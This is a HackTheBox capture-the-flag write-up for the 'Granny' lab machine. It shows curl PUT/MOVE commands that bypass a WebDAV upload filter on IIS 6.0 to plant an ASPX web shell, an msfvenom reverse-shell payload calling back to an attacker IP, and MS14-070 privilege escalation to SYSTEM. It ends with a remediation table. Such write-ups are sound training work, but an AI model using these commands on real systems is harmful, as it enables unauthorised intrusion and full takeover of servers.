# Granny — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.151.199 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

**Granny** is a HackTheBox machine built around a WebDAV extension-filter bypass on IIS 6.0 that allows uploading an executable ASPX web shell, leading to remote code execution and, from there, local privilege escalation through a Windows Server 2003 kernel vulnerability to SYSTEM.

**Attack chain:** WebDAV Remote Code Execution → NETWORK SERVICE → MS14-070 Privilege Escalation → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.151.199

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
| http-methods: 
|_  Potentially risky methods: TRACE DELETE COPY MOVE PROPFIND PROPPATCH SEARCH MKCOL LOCK UNLOCK PUT
|_http-server-header: Microsoft-IIS/6.0
| http-webdav-scan: 
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK
|   WebDAV type: Unknown
|   Server Date: Thu, 17 Dec 2026 11:27:12 GMT
|   Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
|_  Server Type: Microsoft-IIS/6.0
|_http-title: Under Construction
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan found Microsoft IIS 6.0 with WebDAV enabled and several risky HTTP methods exposed, a misconfiguration that allows arbitrary file uploads.

Browsing to port 80 confirmed the Under Construction default page.

![IIS 6.0 default Under Construction page](images/02-under-construction.png)

## 2. Remote Code Execution via WebDAV

WebDAV support was confirmed with `davtest`, which probes file upload and execution across multiple extensions:

```
davtest -url http://10.129.151.199/

********************************************************
 Testing DAV connection
OPEN            SUCCEED:                http://10.129.151.199
********************************************************
NOTE    Random string for this session: Y2Ycy6w
********************************************************
 Creating directory
MKCOL           SUCCEED:                Created http://10.129.151.199/DavTestDir_Y2Ycy6w
********************************************************
 Sending test files
PUT     txt     SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.txt
PUT     jsp     SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.jsp
PUT     pl      SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.pl
PUT     aspx    FAIL
PUT     shtml   FAIL
PUT     cgi     FAIL
PUT     php     SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.php
PUT     asp     FAIL
PUT     html    SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.html
PUT     jhtml   SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.jhtml
PUT     cfm     SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.cfm
********************************************************
 Checking for test file execution
EXEC    txt     SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.txt
EXEC    txt     FAIL
EXEC    jsp     FAIL
EXEC    pl      FAIL
EXEC    php     FAIL
EXEC    html    SUCCEED:        http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.html
EXEC    html    FAIL
EXEC    jhtml   FAIL
EXEC    cfm     FAIL

********************************************************
/usr/bin/davtest Summary:
Created: http://10.129.151.199/DavTestDir_Y2Ycy6w
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.txt
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.jsp
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.pl
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.php
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.html
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.jhtml
PUT File: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.cfm
Executes: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.txt
Executes: http://10.129.151.199/DavTestDir_Y2Ycy6w/davtest_Y2Ycy6w.html
```

Direct upload of an `.aspx` web shell was blocked by the same extension filter, but `.txt` files could be uploaded and executed, so `cmdasp.aspx` was staged as a `.txt` file through `PUT`:

```
curl -X PUT http://10.129.151.199/cmdasp.txt -d @cmdasp.aspx
```

It was then renamed to `.aspx` with the WebDAV `MOVE` method, bypassing the extension filter entirely:

```
curl -X MOVE http://10.129.151.199/cmdasp.txt -H "Destination: http://10.129.151.199/cmdasp.aspx"
```

The `cmdasp.aspx` web shell loaded successfully, confirming code execution:

![cmdasp.aspx web shell deployed via WebDAV](images/03-webshell-deployed.png)

Initial commands through the web shell enumerated the filesystem:

![C drive directory listing via the web shell](images/04-dir-c.png)

![Inetpub directory listing via the web shell](images/05-dir-inetpub.png)

A Meterpreter payload was generated with `msfvenom`:

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.15.130 LPORT=4444 -f exe -o virus.exe

Payload size: 355 bytes
Final size of exe file: 7168 bytes
Saved as: virus.exe
```

The payload was served over SMB with `impacket-smbserver`:

```
sudo impacket-smbserver share . -smb2support
```

The payload was copied to the target through the web shell:

![Payload copied to the target via the web shell](images/06-payload-copied.png)

Executed directly from the IIS web root through the web shell, it triggered a connection that a Metasploit listener caught as a Meterpreter session:

![Meterpreter session opened via the ASPX web shell](images/07-meterpreter-network-service.png)

## 3. Privilege Escalation via MS14-070

With the session backgrounded, `post/multi/recon/local_exploit_suggester` was run against it to identify local privilege escalation paths:

```
msf exploit(multi/handler) > use post/multi/recon/local_exploit_suggester
msf post(multi/recon/local_exploit_suggester) > set session 1
msf post(multi/recon/local_exploit_suggester) > exploit
```

```
[*] 10.129.151.199 - Collecting local exploits for x86/windows...
[*] 10.129.151.199 - 268 exploit checks are being tried...
[+] 10.129.151.199 - exploit/windows/local/ms10_015_kitrap0d: The service is running, but could not be validated. Version Windows Server 2003 detected but not confirmed vulnerable
[+] 10.129.151.199 - exploit/windows/local/ms14_058_track_popup_menu: The target appears to be vulnerable. Revision 3959 appears vulnerable
[+] 10.129.151.199 - exploit/windows/local/ms14_070_tcpip_ioctl: The target appears to be vulnerable. Revision 3959 appears vulnerable
[+] 10.129.151.199 - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable. Revision 3959 appears vulnerable
[+] 10.129.151.199 - exploit/windows/local/ms16_016_webdav: The service is running, but could not be validated. 32-bit target detected
[+] 10.129.151.199 - exploit/windows/local/ms16_075_reflection: The target appears to be vulnerable. Target appears vulnerable
[+] 10.129.151.199 - exploit/windows/local/ppr_flatten_rec: The target appears to be vulnerable. Revision 3959 appears vulnerable
[+] 10.129.151.199 - exploit/windows/persistence/bits: The target is vulnerable. Likely exploitable
[+] 10.129.151.199 - exploit/windows/persistence/registry_userinit: The target is vulnerable. Registry likely exploitable
[+] 10.129.151.199 - exploit/windows/persistence/userinit_mpr_logon_script: The target is vulnerable. Registry path is writable
```

Of the ten flagged modules, `ms14_070_tcpip_ioctl`, a TCP/IP ioctl kernel-mode privilege escalation affecting Windows Server 2003, was selected and configured:

```
msf post(multi/recon/local_exploit_suggester) > use exploit/windows/local/ms14_070_tcpip_ioctl
msf exploit(windows/local/ms14_070_tcpip_ioctl) > set session 1
msf exploit(windows/local/ms14_070_tcpip_ioctl) > set lhost 10.10.15.130
```

![Meterpreter session opened via MS14-070](images/08-meterpreter-system.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

Both target files were present directly on the desktops of `Lakis` and `Administrator`:

![User target file](images/09-user-flag.png)

![System target file](images/10-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| WebDAV was enabled on IIS 6.0 with `PUT` and `MOVE` allowed, letting an uploaded file be renamed to an executable `.aspx` extension and bypass the upload filter | Disable WebDAV on production web servers, or restrict allowed HTTP methods to `GET`, `HEAD`, and `POST` |
| The host was missing the MS14-070 security update, leaving a kernel-mode TCP/IP vulnerability exploitable by any local process to gain SYSTEM | Apply current security patches and retire unsupported Windows Server 2003 hosts |
